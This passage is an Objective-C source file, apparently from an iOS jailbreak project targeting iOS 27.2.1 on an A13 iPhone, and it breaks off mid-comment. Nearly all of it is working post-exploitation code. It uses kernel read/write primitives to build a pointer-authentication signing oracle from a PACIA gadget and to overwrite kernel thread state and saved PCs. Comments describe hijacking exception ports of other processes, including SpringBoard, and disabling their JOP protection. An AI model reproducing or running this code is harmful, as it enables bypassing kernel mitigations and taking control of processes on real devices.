//
//  remotecall.m
//  frankiesl0p
//
//  RemoteCall for iPhone12,8 / iOS 27.2.1 (24B156).
//
//  Step 1 (this file, self-test): validate the Mach exception path used to
//  capture a remote function's return value.  A thread is created in our own
//  task, pointed at getpid(), and its LR is set to a faulting address.  The
//  kernel raises an exception to our port with the returned x0 in the state.
//  This uses only public Mach APIs and does not write kernel memory.
//

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <pthread.h>
#import <dlfcn.h>
#import <string.h>
#import <stdlib.h>
#import <sys/sysctl.h>
#import <sys/time.h>
#import <math.h>

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

typedef struct {
    uint64_t __x[29];
    uint64_t __fp;
    uint64_t __lr;
    uint64_t __sp;
    uint64_t __pc;
    uint32_t __cpsr;
    uint32_t __flags;
} rc_thread_state64;

#define RC_EXCEPTION_MSG_SIZE   0x160
#define RC_EXCEPTION_REPLY_SIZE 0x13c

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t old_stateCnt;
    rc_thread_state64 threadState;
    uint64_t padding[2];
} rc_exception_message;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t RetCode;
    uint32_t flavor;
    uint32_t new_stateCnt;
    rc_thread_state64 threadState;
} __attribute__((packed)) rc_exception_reply;

static mach_port_t rc_create_exception_port(void)
{
    mach_port_options_t options = {
        .flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT,
        .mpl   = { .mpl_qlimit = 0 }
    };
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] mach_port_construct failed kr=%#x (%s)", kr,
              mach_error_string(kr));
        return MACH_PORT_NULL;
    }
    return port;
}

static void rc_reply_with_state(rc_exception_message *exc,
                                rc_thread_state64 *state)
{
    uint8_t replyBuf[RC_EXCEPTION_REPLY_SIZE] = {0};
    rc_exception_reply *reply = (rc_exception_reply *)replyBuf;
    reply->Head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->Head.msgh_size = RC_EXCEPTION_REPLY_SIZE;
    reply->Head.msgh_remote_port = exc->Head.msgh_remote_port;
    reply->Head.msgh_local_port = MACH_PORT_NULL;
    reply->Head.msgh_id = exc->Head.msgh_id + 100;
    reply->NDR = exc->NDR;
    reply->RetCode = 0;
    reply->flavor = ARM_THREAD_STATE64;
    reply->new_stateCnt = ARM_THREAD_STATE64_COUNT;
    memcpy(&reply->threadState, state, sizeof(rc_thread_state64));
    kern_return_t kr = mach_msg((mach_msg_header_t *)replyBuf, MACH_SEND_MSG,
                                RC_EXCEPTION_REPLY_SIZE, 0, MACH_PORT_NULL,
                                MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] exception reply failed kr=%#x (%s)", kr,
              mach_error_string(kr));
    }
}

int frankiesl0p_rc_exctest(void)
{
    NSLog(@"[rc] exctest start");

    mach_port_t exPort = rc_create_exception_port();
    if (!exPort) return -1;

    mach_port_t thread = MACH_PORT_NULL;
    kern_return_t kr = thread_create(mach_task_self(), &thread);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] thread_create failed kr=%#x (%s)", kr,
              mach_error_string(kr));
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }

    kr = thread_set_exception_ports(thread,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION, exPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] thread_set_exception_ports failed kr=%#x (%s)", kr,
              mach_error_string(kr));
        thread_terminate(thread);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }

    void *stack = malloc(0x8000);
    memset(stack, 0, 0x8000);
    uint64_t sp = (uint64_t)(uintptr_t)stack + 0x4000;
    void *getpidPtr = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidPtr) {
        NSLog(@"[rc] getpid not found");
        thread_terminate(thread);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }

    rc_thread_state64 state;
    memset(&state, 0, sizeof(state));
    state.__sp = sp;
    state.__pc = (uint64_t)(uintptr_t)getpidPtr;
    state.__lr = 0x401;
    state.__cpsr = 0;
    state.__flags = 0;

    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kr = thread_get_state(thread, ARM_THREAD_STATE64, (thread_state_t)&state,
                          &count);
    // Build our own state anyway; the get above only logs the default shape.
    memset(&state, 0, sizeof(state));
    state.__sp = sp;
    state.__pc = (uint64_t)(uintptr_t)getpidPtr;
    state.__lr = 0x401;

    kr = thread_set_state(thread, ARM_THREAD_STATE64,
                          (thread_state_t)&state, ARM_THREAD_STATE64_COUNT);
    NSLog(@"[rc] thread_set_state kr=%#x (%s)", kr, mach_error_string(kr));
    if (kr != KERN_SUCCESS) {
        thread_terminate(thread);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }

    kr = thread_resume(thread);
    NSLog(@"[rc] thread_resume kr=%#x (%s)", kr, mach_error_string(kr));

    rc_exception_message exc;
    memset(&exc, 0, sizeof(exc));
    kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                  RC_EXCEPTION_MSG_SIZE, exPort, 5000, MACH_PORT_NULL);
    NSLog(@"[rc] mach_msg kr=%#x (%s) size=%u id=%#x exception=%#x "
          "codeCnt=%u pc=%#llx lr=%#llx sp=%#llx x0=%#llx flags=%#x",
          kr, mach_error_string(kr), exc.Head.msgh_size, exc.Head.msgh_id,
          exc.exception, exc.codeCnt, exc.threadState.__pc,
          exc.threadState.__lr, exc.threadState.__sp,
          exc.threadState.__x[0], exc.threadState.__flags);

    int ok = 0;
    if (kr == KERN_SUCCESS) {
        uint64_t ret = exc.threadState.__x[0];
        ok = (ret == (uint64_t)getpid());
        NSLog(@"[rc] captured return=%#llx expected=%#llx -> %s", ret,
              (uint64_t)getpid(), ok ? "PASS" : "MISMATCH");
        rc_reply_with_state(&exc, &exc.threadState);
    } else {
        NSLog(@"[rc] exception receive failed");
    }

    thread_terminate(thread);
    mach_port_destruct(mach_task_self(), exPort, 0, 0);
    free(stack);
    NSLog(@"[rc] exctest done ok=%d", ok);
    return ok ? 0 : -1;
}

// ---------------------------------------------------------------------------
// PAC oracle self-test (own process, uses kernel RW)
// ---------------------------------------------------------------------------

#import "rc_compat.h"
#import <mach-o/dyld.h>
#import <mach-o/getsect.h>
#import "krw.h"

#define RC_THREAD_MAX 64

static int rc_task_thread_list(uint64_t task, uint64_t *out, int max)
{
    uint64_t headAddr = task + 0x50;
    uint64_t cur = kread64(headAddr);
    int count = 0;
    for (int i = 0; i < max + 16 && cur && cur != headAddr; i++) {
        if ((cur >> 48) != 0xffff) break;
        uint64_t tro = kread64(cur + 0x408);
        if (tro && (kread64(tro) == cur)) {
            if (count < max) out[count++] = cur;
        }
        cur = kread64(cur + 0x3f8);
    }
    return count;
}

static uint32_t g_rcPaciaRd = 0, g_rcPaciaRn = 0, g_rcPaciaCap = 0;

static uint64_t rc_find_pacia_gadget(void)
{
    uint32_t total = _dyld_image_count();
    uint64_t scanned = 0;
    for (uint32_t pass = 0; pass < 2; pass++) {
        if (pass == 1) {
            dlopen("/usr/lib/swift/libswiftCore.dylib", RTLD_NOW);
            total = _dyld_image_count();
            scanned = 0;
        }
        for (uint32_t i = 0; i < total; i++) {
            const struct mach_header_64 *mh =
                (const struct mach_header_64 *)_dyld_get_image_header(i);
            if (!mh || mh->magic != MH_MAGIC_64) continue;
            unsigned long size = 0;
            uint8_t *data = (uint8_t *)getsectiondata(mh, "__TEXT", "__text", &size);
            if (!data) continue;
            if (size > 0x2000000) size = 0x2000000;
            for (unsigned long o = 0; o + 12 <= size; o += 4) {
                uint32_t w = *(uint32_t *)(data + o);
                if ((w & 0xFFFF0000) != 0xDAC10000) continue;
                uint32_t rd = w & 0x1F;
                uint32_t rn = (w >> 5) & 0x1F;
                if (rd == 31 || rn == 31 || rd == 29 || rn == 29) continue;
                uint32_t n1 = *(uint32_t *)(data + o + 4);
                uint32_t n2 = *(uint32_t *)(data + o + 8);
                BOOL direct = (n1 == 0xD65F03C0);
                BOOL withMov = ((n1 & 0xFFE0FFFF) == 0xAA0003E0 + 0) ? NO : NO;
                // mov xK, Rd form: 0xAA0003E0 | (Rd << 16) | K
                BOOL movThenRet = NO; uint32_t k = 0;
                if ((n1 & 0xFFE0FC1F) == 0xAA0003E0 && n2 == 0xD65F03C0) {
                    movThenRet = YES;
                    k = n1 & 0x1F;
                    if (k == rd) movThenRet = NO;
                }
                if (!direct && !movThenRet) continue;
                NSLog(@"[rc] pacia gadget in %s at %#llx rd=x%u rn=x%u %s",
                      _dyld_get_image_name(i), (uint64_t)(uintptr_t)(data + o),
                      rd, rn, direct ? "ret" : "mov-ret");
                g_rcPaciaRd = rd;
                g_rcPaciaRn = rn;
                g_rcPaciaCap = direct ? rd : k;
                return (uint64_t)(uintptr_t)(data + o);
            }
            scanned += size;
            if (scanned > 0x6000000) break;
        }
    }
    return 0;
}

static mach_port_t g_rcLastGadgetPort = MACH_PORT_NULL;

// Runs the pacia gadget in a suspended thread and captures the signature.
// The thread is left parked in the exception (not terminated) so its key
// fields can be inspected afterwards.
static int rc_run_gadget(mach_port_t thr, uint64_t gadget, uint64_t ptr,
                         uint64_t mod, uint64_t *out)
{
    mach_port_t exPort = rc_create_exception_port();
    if (!exPort) return -1;
    kern_return_t kr = thread_set_exception_ports(thr,
        EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION, exPort,
        EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] set exc ports kr=%#x", kr);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }
    void *stack = malloc(0x4000);
    if (!stack) return -1;
    memset(stack, 0, 0x4000);

    rc_thread_state64 st;
    memset(&st, 0, sizeof(st));
    st.__sp = (uint64_t)(uintptr_t)stack + 0x3000;
    st.__pc = gadget;
    st.__lr = 0x401;
    st.__x[g_rcPaciaRd] = ptr;
    st.__x[g_rcPaciaRn] = mod;
    kr = thread_set_state(thr, ARM_THREAD_STATE64, (thread_state_t)&st,
                          ARM_THREAD_STATE64_COUNT);
    if (kr == KERN_SUCCESS) kr = thread_resume(thr);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] gadget bootstrap kr=%#x", kr);
        thread_terminate(thr);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        free(stack);
        return -1;
    }
    rc_exception_message exc;
    memset(&exc, 0, sizeof(exc));
    kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                  RC_EXCEPTION_MSG_SIZE, exPort, 5000, MACH_PORT_NULL);
    int ok = 0;
    if (kr == KERN_SUCCESS) {
        *out = exc.threadState.__x[g_rcPaciaCap];
        ok = 1;
        rc_reply_with_state(&exc, &exc.threadState);
    }
    free(stack);
    if (!ok) {
        thread_terminate(thr);
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        return -1;
    }
    g_rcLastGadgetPort = exPort;
    return 0;
}

static mach_port_t rc_new_thread(uint64_t task, uint64_t *baseOut)
{
    uint64_t before[RC_THREAD_MAX] = {0};
    int nBefore = rc_task_thread_list(task, before, RC_THREAD_MAX);
    mach_port_t thr = MACH_PORT_NULL;
    if (thread_create(mach_task_self(), &thr) != KERN_SUCCESS) return 0;
    usleep(20000);
    uint64_t after[RC_THREAD_MAX] = {0};
    int nAfter = rc_task_thread_list(task, after, RC_THREAD_MAX);
    uint64_t found = 0;
    for (int i = 0; i < nAfter && !found; i++) {
        BOOL seen = NO;
        for (int j = 0; j < nBefore; j++) {
            if (before[j] == after[i]) { seen = YES; break; }
        }
        if (!seen) found = after[i];
    }
    if (!found) {
        NSLog(@"[rc] new thread base not found (before=%d after=%d)",
              nBefore, nAfter);
    }
    *baseOut = found;
    return thr;
}

int frankiesl0p_rc_oracletest(void)
{
    NSLog(@"[rc] oracletest start");
    jbinfo_initialize_boot_constants();
    libjailbreak_translation_init();
    uint64_t task = proc_self() + ksizeof(proc);
    uint64_t gadget = rc_find_pacia_gadget();
    NSLog(@"[rc] gadget=%#llx rd=x%u rn=x%u cap=x%u task=%#llx", gadget,
          g_rcPaciaRd, g_rcPaciaRn, g_rcPaciaCap, task);
    if (!gadget) return -1;

    uint64_t ptr = 0x1122334455ULL, mod = 0x6789;
    uint64_t baseA = 0;
    mach_port_t thrA = rc_new_thread(task, &baseA);
    NSLog(@"[rc] thread A port=%#x base=%#llx", thrA, baseA);
    if (!thrA || !baseA) return -1;
    uint64_t sigA = 0;
    int rA = rc_run_gadget(thrA, gadget, ptr, mod, &sigA);
    NSLog(@"[rc] thread A sig=%#llx rc=%d", sigA, rA);

    static const uint32_t kCandidates[] = {
        0x1b8, 0x1c0, 0x1c8, 0x1a0, 0x1a8, 0x1b0, 0x1d0, 0x1d8,
        0x1e0, 0x160, 0x168, 0x170, 0x178, 0x180, 0x188, 0x190,
        0x198, 0x1e8, 0x1f0, 0x1f8,
    };
    // Snapshot A's candidate fields while A is parked in the exception.
    uint64_t sourcePairs[sizeof(kCandidates) / sizeof(kCandidates[0])][2];
    for (size_t ci = 0; ci < sizeof(kCandidates) / sizeof(kCandidates[0]); ci++) {
        uint32_t off = kCandidates[ci];
        sourcePairs[ci][0] = kread64(baseA + off);
        sourcePairs[ci][1] = kread64(baseA + off + 8);
        NSLog(@"[rc] A[%#x]=%016llx,%016llx", off, sourcePairs[ci][0],
              sourcePairs[ci][1]);
    }
    int passCount = 0;
    for (size_t ci = 0; ci < sizeof(kCandidates) / sizeof(kCandidates[0]); ci++) {
        uint32_t off = kCandidates[ci];
        uint64_t baseB = 0;
        mach_port_t thrB = rc_new_thread(task, &baseB);
        if (!thrB || !baseB) continue;
        uint64_t orig[2] = { kread64(baseB + off), kread64(baseB + off + 8) };
        uint64_t src[2] = { sourcePairs[ci][0], sourcePairs[ci][1] };
        int w = krw_kwritebuf(baseB + off, src, sizeof(src));
        uint64_t sigB = 0;
        int rB = rc_run_gadget(thrB, gadget, ptr, mod, &sigB);
        BOOL pass = (rB == 0 && sigB == sigA);
        NSLog(@"[rc] cand %#x src=%016llx,%016llx sigB=%#llx rc=%d %s",
              off, src[0], src[1], sigB, rB, pass ? "PASS" : "no");
        if (pass) passCount++;
        // Best-effort restore of the candidate fields.
        krw_kwritebuf(baseB + off, orig, sizeof(orig));
        if (pass) break;
    }
    if (passCount == 0) {
        // Fallback: copy the machine area below the saved-state pointers.
        // Leaves B's own 0x108/0x110 state pointers untouched.
        uint64_t baseB = 0;
        mach_port_t thrB = rc_new_thread(task, &baseB);
        if (thrB && baseB) {
            uint8_t chunk[0x40];
            int copyOK = 1;
            for (uint32_t off = 0x120; off < 0x300; off += sizeof(chunk)) {
                if (kreadbuf(baseA + off, chunk, sizeof(chunk)) != 0) {
                    copyOK = 0;
                    break;
                }
                if (krw_kwritebuf(baseB + off, chunk, sizeof(chunk)) != 0) {
                    copyOK = 0;
                    break;
                }
            }
            uint64_t sigB = 0;
            int rB = copyOK ? rc_run_gadget(thrB, gadget, ptr, mod, &sigB) : -1;
            BOOL pass = (rB == 0 && sigB == sigA);
            NSLog(@"[rc] machine-area copy copyOK=%d sigB=%#llx %s", copyOK,
                  sigB, pass ? "PASS" : "no");
            if (pass) passCount++;
        }
    }
    NSLog(@"[rc] oracletest done passes=%d", passCount);
    return passCount ? 0 : -1;
}

// ---------------------------------------------------------------------------
// Saved-state patch self-test: block a thread of our own in mach_msg_trap,
// overwrite its saved user PC with the unmapped address 0x1, wake it with a
// message, and catch the resulting fault on our exception port.
// ---------------------------------------------------------------------------

#define RC_OFF_THREAD_STATE_PTR 0x108   // struct thread -> arm_saved_state64
#define RC_OFF_STATE_PC         0x100
#define RC_OFF_STATE_LR         0xf0
#define RC_OFF_STATE_SP         0xf8

static uint64_t rc_unpac_ptr(uint64_t v)
{
    if (!v) return 0;
    // The kernel VA space is 39-bit wide: bits 63..39 are sign extension in
    // the clear, and the ptrauth discriminator replaces them after signing.
    // 24B156 confirmed this: a signed kstackptr read back as
    // 0x0fc4eb676d48bf30, whose 40-bit mask lands outside any canonical
    // range while the 39-bit form 0xffffffe76d48bf30 is a 16K-aligned
    // saved-state block.  Keep bits 38..0 and sign-extend bit 38.
    return (v & 0x7FFFFFFFFFULL) | 0xFFFFFF8000000000ULL;
}

static uint64_t rc_saved_state_ptr(uint64_t threadBase)
{
    uint64_t raw = kread64(threadBase + RC_OFF_THREAD_STATE_PTR);
    return rc_unpac_ptr(raw);
}

int frankiesl0p_rc_statetest(void)
{
    NSLog(@"[rc] statetest start");
    jbinfo_initialize_boot_constants();
    libjailbreak_translation_init();
    uint64_t task = proc_self() + ksizeof(proc);

    mach_port_t rcvPort = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcvPort);
    mach_port_insert_right(mach_task_self(), rcvPort, rcvPort,
                           MACH_MSG_TYPE_MAKE_SEND);
    mach_port_t exPort = rc_create_exception_port();
    if (!rcvPort || !exPort) return -1;

    uint64_t base = 0;
    mach_port_t thr = rc_new_thread(task, &base);
    NSLog(@"[rc] state thread port=%#x base=%#llx", thr, base);
    if (!thr || !base) return -1;

    thread_set_exception_ports(thr, EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION,
        exPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);

    void *stack = malloc(0x8000);
    void *msgBuf = calloc(1, 0x1000);
    if (!stack || !msgBuf) return -1;
    memset(stack, 0, 0x8000);
    void *machMsgTrap = dlsym(RTLD_DEFAULT, "mach_msg_trap");
    NSLog(@"[rc] mach_msg_trap=%p", machMsgTrap);
    if (!machMsgTrap) return -1;

    rc_thread_state64 st;
    memset(&st, 0, sizeof(st));
    st.__sp = (uint64_t)(uintptr_t)stack + 0x7000;
    st.__pc = (uint64_t)(uintptr_t)machMsgTrap;
    st.__lr = 0x401;
    st.__x[0] = (uint64_t)(uintptr_t)msgBuf;
    st.__x[1] = 2;              // MACH_RCV_MSG
    st.__x[2] = 0;              // send_size
    st.__x[3] = 0x100;          // rcv_size
    st.__x[4] = rcvPort;        // rcv_name
    st.__x[5] = 0;              // MACH_MSG_TIMEOUT_NONE
    st.__x[6] = 0;              // notify
    kern_return_t kr = thread_set_state(thr, ARM_THREAD_STATE64,
        (thread_state_t)&st, ARM_THREAD_STATE64_COUNT);
    if (kr == KERN_SUCCESS) kr = thread_resume(thr);
    NSLog(@"[rc] blocked thread bootstrap kr=%#x (%s)", kr,
          mach_error_string(kr));

    usleep(150000);
    uint64_t statePtr = rc_saved_state_ptr(base);
    uint64_t pc = statePtr ? kread64(statePtr + RC_OFF_STATE_PC) : 0;
    uint64_t lr = statePtr ? kread64(statePtr + RC_OFF_STATE_LR) : 0;
    uint64_t sp = statePtr ? kread64(statePtr + RC_OFF_STATE_SP) : 0;
    NSLog(@"[rc] state ptr=%#llx pc=%#llx lr=%#llx sp=%#llx", statePtr, pc, lr, sp);

    int ok = 0;
    if (statePtr && (pc >> 40) == 0 && pc != 0) {
        uint64_t badPc = 0x1;
        int w = krw_kwritebuf(statePtr + RC_OFF_STATE_PC, &badPc, 8);
        NSLog(@"[rc] state PC patch w=%d", w);
        // Wake the blocked receive.
        uint8_t sendBuf[0x18] = {0};
        mach_msg_header_t *hdr = (mach_msg_header_t *)sendBuf;
        hdr->msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
        hdr->msgh_size = 0x18;
        hdr->msgh_remote_port = rcvPort;
        hdr->msgh_local_port = MACH_PORT_NULL;
        hdr->msgh_id = 0x1234;
        kr = mach_msg(hdr, MACH_SEND_MSG, 0x18, 0, MACH_PORT_NULL,
                      MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
        NSLog(@"[rc] wake send kr=%#x (%s)", kr, mach_error_string(kr));

        rc_exception_message exc;
        memset(&exc, 0, sizeof(exc));
        kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                      RC_EXCEPTION_MSG_SIZE, exPort, 5000, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) {
            NSLog(@"[rc] fault state exception=%#x pc=%#llx lr=%#llx x0=%#llx",
                  exc.exception, exc.threadState.__pc, exc.threadState.__lr,
                  exc.threadState.__x[0]);
            ok = (exc.threadState.__pc == 0x1);
            rc_reply_with_state(&exc, &exc.threadState);
        } else {
            NSLog(@"[rc] no fault exception kr=%#x (%s)", kr,
                  mach_error_string(kr));
        }
    }

    thread_terminate(thr);
    mach_port_destruct(mach_task_self(), exPort, 0, 0);
    mach_port_destruct(mach_task_self(), rcvPort, 0, 0);
    free(stack);
    free(msgBuf);
    NSLog(@"[rc] statetest done ok=%d", ok);
    return ok ? 0 : -1;
}

// ---------------------------------------------------------------------------
// RemoteCall core for iOS 27.2.1 (24B156, A13)
//
// Mechanism (same as darksword's TaskRop, offsets re-measured for 27):
//  1. A suspended syscall thread is pointed at thread_set_exception_ports()
//     with a suspended dummy thread as its argument.  The dummy's lck_mtx
//     owner field is set to this thread's ctid first, so the kernel blocks
//     inside thread_set_exception_ports_internal() *after* it fetched
//     tro = get_thread_ro(dummy) into a stack local.
//  2. The tro local on the syscall thread's kernel stack is overwritten with
//     the target thread's tro.  Releasing the mutex lets the kernel install
//     our exception port into the target's thread_ro through its own,
//     authorized zalloc_ro path.
//  3. A guard AST is injected into the target thread (mach_exc_info + ast).
//     The non-fatal EXC_GUARD is delivered to our port, giving us the
//     thread's state.  Every reply goes through thread_set_state, which
//     re-signs the JOP hash, so we never patch the saved state directly.
//  4. The thread is parked on an unmapped PC; every remote call consumes the
//     parked fault, runs the function, and re-parks the thread on the return
//     fault.  Finally the original state restores the thread.
// ---------------------------------------------------------------------------

// Live-verified offsets (24B156, A13).
#define RC_TASK_THREADS         0x50    // task.threads queue head (next at +0x50)
#define RC_TASK_ITK_SPACE       0x310
#define RC_TASK_EXC_GUARD       0x5ec   // task_exc_guard (32-bit)
#define RC_PROC_NAME            0x55c
#define RC_THREAD_CHAIN         0x3f8   // thread.task_threads.next
#define RC_THREAD_T_TRO         0x408
#define RC_THREAD_MUTEX_DATA    0x430   // thread.ast(0x424)+4 = mutex, state.data at +8
#define RC_THREAD_CTID          0x4d8   // ctid: unlock fast path reads current_thread+0x4d8 as owner
#define RC_TRO_PROC             0x18
#define RC_TRO_TASK             0x28
#define RC_TRO_EXC_ACTIONS      0x30
#define RC_THREAD_SAVED_STATE   0x108
#define RC_STATE_PC             0x100
#define RC_STATE_LR             0xf0
#define RC_STATE_SP             0xf8
#define RC_STATE_FLAGS          0x10c
#define RC_THREAD_AST           0x424   // statically verified in ast_taken
#define RC_CPU_DATA_P           0x1b0   // thread.machine.cpuDatap
#define RC_CPU_ACTIVE_THREAD    0x30    // cpu_data.active_thread
#define RC_CPU_PENDING_AST      0x4c    // cpu_data.cpu_pending_ast
#define RC_THREAD_EXC_OSREASON  0x3a8
#define RC_THREAD_EXC_TYPE      0x3ac
#define RC_THREAD_EXC_CODE      0x3b0
#define RC_THREAD_EXC_SUBCODE   0x3b8
// 24B156 machine_thread starts at thread+0x100.  machine_thread_create
// (static 0xa2df4b4 / 0xa2df4e4) zeroes arm_machine_flags and stores 1 when
// task->disable_user_jop (task+0x358) is set, so in this build
// ARM_MACHINE_THREAD_DISABLE_USER_JOP is bit 0.  thread+0x104..0x107 is the
// alignment padding before machine.contextData at 0x108.  With the bit set,
// machine_thread_state_convert_{to,from}_user take the early NO_PTRAUTH
// return and exception-reply states are applied without authenticating
// pc/lr with the target's process JOP key -- required for platform tasks
// such as SpringBoard, whose key a userland signer cannot reproduce.
#define RC_THREAD_MACHINE_FLAGS 0x100
#define RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP 0x1
// thread->options (uint16_t at thread+0xc8; verified in 24B156
// thread_set_state_internal as `ldrsh w8,[x19,#0xc8]; tbz w8,#0x1f`).
// TH_IN_MACH_EXCEPTION makes thread_set_state_allowed deny a cross-task
// state change on a platform target and emit a *fatal* MACH_PORT guard
// (reason 12, kGUARD_EXC_THREAD_SET_STATE class) -- that is what killed
// SpringBoard on the first signed-state attempts.  exception_deliver sets
// the bit when it delivers and clears it on exit, so clearing it on the
// parked target before each reply is the sanctioned fast path the kernel
// itself takes for same-task handlers.  It is a bit-CLEAR, so it needs the
// exact zero store, not the max carrier.
#define RC_THREAD_OPTIONS 0xc8
#define RC_TH_IN_MACH_EXCEPTION 0x8000

#define RC_AST_MACH_EXCEPTION       0x1000
#define RC_OS_REASON_GUARD          23
#define RC_GUARD_TYPE_MACH_PORT     0x1
// > MAX_OPTIONAL_kGUARD_EXC_CODE: never fatal, even if the task has
// TASK_EXC_GUARD_MP_FATAL set (that bit is only honored for reasons that are
// not "always non-fatal").
#define RC_GUARD_EXC_NON_FATAL      0x00100000
// 13432 mach-port guard flags (verified in mach_port_guard_ast):
// MP_DELIVER=bit4, MP_ONCE=bit5, MP_CORPSE=bit6, MP_FATAL=bit7.
#define RC_TASK_EXC_GUARD_MP_DELIVER 0x10
#define RC_TASK_EXC_GUARD_MP_CORPSE  0x40
#define RC_TASK_EXC_GUARD_MP_FATAL   0x80

#define RC_EA_STRIDE      0x20
#define RC_EA_PORT        0x00
#define RC_EA_FLAVOR      0x08
#define RC_EA_BEHAVIOR    0x0c
#define RC_EXC_GUARD_TYPE       12
#define RC_EXC_BAD_ACCESS_TYPE  1
#define RC_FAKE_LR        0x401
#define RC_FAKE_PC        0x1
#define RC_EXC_BEHAVIOR   (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define RC_INSTALL_MASK   (EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS)
#define RC_LOCK_RELEASE  0x40000000     // lck_mtx: NEEDS_WAKEUP, owner 0

// pthread private API used to build suspended threads.
extern int pthread_create_suspended_np(pthread_t * __restrict,
    const pthread_attr_t * __restrict, void *(*)(void *), void *);
extern mach_port_t pthread_mach_thread_np(pthread_t);

// Kernel pointer accepted for reads.  The zone map's placement moves with
// KASLR and the device's RAM: threads have been seen at 0xffffffdf (GEN1)
// and at 0xffffffe5 (DATA) on different boots.  Accept the whole kernel area
// below the image; actual mappedness is checked with kvtophys before every
// read, which is safe (it only walks page tables).
static BOOL rc_kptr_ok(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

static BOOL rc_read_safe(uint64_t va, void *out, size_t len)
{
    if (!rc_kptr_ok(va) || !rc_kptr_ok(va + len - 1)) return NO;
    return kreadbuf(va, out, len) == 0;
}

static uint64_t rc64_safe(uint64_t va)
{
    uint64_t v = 0;
    rc_read_safe(va, &v, 8);
    return v;
}

static uint32_t rc32_safe(uint64_t va)
{
    uint32_t v = 0;
    rc_read_safe(va, &v, 4);
    return v;
}

// Disable user JOP on a target thread (24B156).  Platform tasks have
// task->disable_user_jop clear, so their exception-reply state is PAC-signed
// with a per-task JOP key that userland cannot reproduce.  The kernel's
// conversion path instead honours a raw state once the target thread's
// machine flags carry ARM_MACHINE_THREAD_DISABLE_USER_JOP (bit 0 at
// thread+0x100): machine_thread_state_convert_from_user then returns
// KERN_SUCCESS with NO_PTRAUTH and no authentication, which is exactly what
// a RemoteCall park/reply needs.
//
// The write goes through the H12 max carrier, whose value must have both
// 32-bit lanes nonzero (a 0x17 value with a zero high lane was rejected,
// leaving the target unchanged, while the same qword with a nonzero high
// lane stored).  The high lane of the qword at thread+0x100 is the four
// padding bytes before machine.contextData; setting it to 1 is never read
// and makes the value acceptable.  This is a direct max store (no transient
// zero), so a rejected write leaves the thread untouched.
static BOOL rc_target_disable_user_jop(uint64_t thread)
{
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q, 8)) {
        NSLog(@"[rc] jop: flags read failed thread=%#llx", thread);
        return NO;
    }
    uint32_t flags = (uint32_t)q;
    uint32_t pad = (uint32_t)(q >> 32);
    NSLog(@"[rc] jop: thread=%#llx flags=%#x pad=%#x", thread, flags, pad);
    if (flags & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP) {
        NSLog(@"[rc] jop: already disabled");
        return YES;
    }
    uint64_t desired = (1ULL << 32) |
        (uint64_t)(flags | RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    int r = krw_kmax64(thread + RC_THREAD_MACHINE_FLAGS, desired);
    uint64_t q2 = 0;
    BOOL readOK = rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q2, 8);
    uint32_t flags2 = (uint32_t)q2;
    BOOL ok = (r == 0) && readOK &&
        (flags2 & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP);
    NSLog(@"[rc] jop: kmax r=%d flags_now=%#x pad_now=%#x ok=%d", r, flags2,
          readOK ? (uint32_t)(q2 >> 32) : 0, ok);
    return ok;
}

// Clear TH_IN_MACH_EXCEPTION on a thread parked in one of our exception
